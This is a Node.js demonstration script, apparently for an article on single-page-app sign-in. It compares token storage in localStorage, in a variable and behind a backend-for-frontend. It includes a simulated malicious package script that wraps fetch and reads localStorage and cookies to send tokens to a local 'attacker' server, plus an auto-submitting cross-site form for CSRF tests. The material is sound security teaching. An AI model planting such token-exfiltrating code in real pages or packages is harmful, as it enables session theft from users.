// Runs behind "Signing in from a single-page app": node signin.js steal|cookies|nosession|csrf|expiry
const http = require('http');
const { withPage } = require('../browser/lib');
const { withServer, url, wait } = require('./run');

// ---- the attacker's own server: takes what it is sent, and serves pages that post to the shop
const loot = [];
const attacker = http.createServer((q, s) => {
  if (q.method === 'POST') { let body = ''; q.on('data', d => body += d); q.on('end', () => { loot.push(JSON.parse(body)); s.setHeader('access-control-allow-origin', '*'); s.end(); }); return; }
  const target = new URL(q.url, 'http://x').searchParams.get('target'); s.setHeader('content-type', 'text/html');
  s.end(`<!doctype html><title>Win a kettle</title><link rel="icon" href="data:,">${target ? `<form method="post" action="${url}${target}"><input name="email" value="mallory@example.com"></form><script>document.forms[0].submit()</script>` : ''}`);
});

// ---- the page keeps its token in three places, and a script from a package it uses looks for it
const pages = {
  'in localStorage': async () => { localStorage.token = await (await fetch('/spa/token')).text(); window.load = () => fetch('/remote/orders', { headers: { Authorization: 'Bearer ' + localStorage.token } }); },
  'in a variable': async () => { const token = await (await fetch('/spa/token')).text(); window.load = () => fetch('/remote/orders', { headers: { Authorization: 'Bearer ' + token } }); },
  'on the server': async () => { window.load = () => fetch('/api/orders'); }
};
const evil = home => {
  const real = window.fetch, send = (where, found) => real(home, { method: 'POST', body: JSON.stringify({ where, found }) });
  const run = async () => {
    await send('localStorage', localStorage.token ?? ''); await send('document.cookie', document.cookie);
    window.fetch = (u, o) => { const h = new Headers(o?.headers).get('Authorization'); if (h) send('a wrapped fetch', h.slice(7)); return real(u, o); };
    const r = await real('/api/orders'); await send('its own call to /api/orders', r.ok ? await r.text() : '');
  };
  return run();
};
async function steal() {
  for (const [name, page] of Object.entries(pages)) {
    loot.length = 0;
    await withPage(null, async p => {
      await p.goto(name === 'on the server' ? url + '/bff/login' : url); await p.evaluate(page); await p.evaluate(() => load());
      await p.evaluate(evil, 'http://127.0.0.1:8098/loot'); await p.evaluate(() => load().then(r => r.status)); await wait(100);
    });
    // The browser is closed. What does the attacker still have?
    const token = loot.find(l => l.found.startsWith('ey'))?.found;
    const later = token ? (await fetch(url + '/remote/orders', { headers: { Authorization: 'Bearer ' + token } })).status : 'nothing to use';
    console.log(`the token is ${name}:\n${loot.map(l => `   ${l.where}: ${l.found ? l.found.slice(0, 60) : '(empty)'}`).join('\n')}\n   after the browser is closed: ${later}`);
  }
}

// ---- what the browser holds after signing in
async function cookies() {
  await withPage(null, async (p, _, browser) => {
    const requests = []; p.on('request', r => requests.push(new URL(r.url()).host + new URL(r.url()).pathname));
    await p.goto(url + '/bff/login'); const all = await p.context().cookies(url);
    console.log(`   requests: ${requests.join(' > ')}\n   cookies: ${all.map(c => `${c.name} ${c.value.length} bytes, httpOnly ${c.httpOnly}, secure ${c.secure}, SameSite ${c.sameSite}`).join('\n            ')}`);
    console.log(`   /bff/user: ${await p.evaluate(async () => { const r = await fetch('/bff/user'); return `${r.status} ${await r.text()}`; })}`);
  });
}

// ---- a call without a session
async function nosession() {
  await withPage(null, async p => {
    await p.goto(url);
    for (const path of ['/bff/user', '/api/orders-default', '/api/orders']) console.log(`   ${path}: ${await p.evaluate(async x => { try { const r = await fetch(x); return `${r.status}${r.redirected ? ', after a redirect to ' + r.url : ''}`; } catch (e) { return `${e.name}: ${e.message}`; } }, path)}`);
  });
}

// ---- another page posts a form to the shop, with the cookie of the user
async function csrf() {
  for (const [who, home] of [['another site, 127.0.0.1', 'http://127.0.0.1:8098'], ['the same site, another port', 'http://localhost:8098']]) for (const target of ['/api/email', '/api/email-guarded']) await withPage(null, async p => {
    await p.goto(url + '/bff/login'); await fetch(url + '/api/changes'); await p.goto(`${home}/?target=${target}`); await wait(150);
    console.log(`   ${who} posts to ${target}: ${await (await fetch(url + '/api/changes')).text()} change(s)`);
  });
  await withPage(null, async p => {
    await p.goto(url + '/bff/login'); await p.goto('http://localhost:8098/');
    console.log(`   the same site, with fetch and the header: ${await p.evaluate(u => fetch(u, { method: 'POST', credentials: 'include', headers: { 'X-CSRF': '1' } }).then(r => r.status, e => e.message), url + '/api/email-guarded')}`);
    await p.goto(url); console.log(`   the shop itself, with the header: ${await p.evaluate(() => fetch('/api/email-guarded', { method: 'POST', headers: { 'X-CSRF': '1' } }).then(r => r.status))}`);
  });
}

// ---- the access token is over, and the page sends five calls at once
async function expiry() {
  await fetch(url + '/bff/lifetime?seconds=1', { method: 'POST' });
  await withPage(null, async p => {
    await p.goto(url + '/bff/login'); await wait(1100); await fetch('http://127.0.0.1:8097/refreshes');
    const statuses = await p.evaluate(async () => { const all = await Promise.all(Array.from({ length: 5 }, () => fetch('/api/orders'))); return all.map(r => r.status).join(', '); });
    console.log(`   five calls: ${statuses}; at the provider: ${await (await fetch('http://127.0.0.1:8097/refreshes')).text()}`);
  });
}

const jobs = { steal: [[]], cookies: [[], ['--store', 'server']], nosession: [['--challenge', 'oidc'], []], csrf: [[]], expiry: [['--refresh', 'each'], []] };
(async () => {
  await new Promise(r => attacker.listen(8098, r));
  try { for (const j of process.argv.length > 2 ? process.argv.slice(2) : Object.keys(jobs)) for (const options of jobs[j]) await withServer(async () => { console.log(`== ${j} ${options.join(' ')}`); await { steal, cookies, nosession, csrf, expiry }[j](); }, ...options); }
  finally { attacker.close(); attacker.closeAllConnections(); }
})().catch(e => { console.error(e); process.exitCode = 1; });
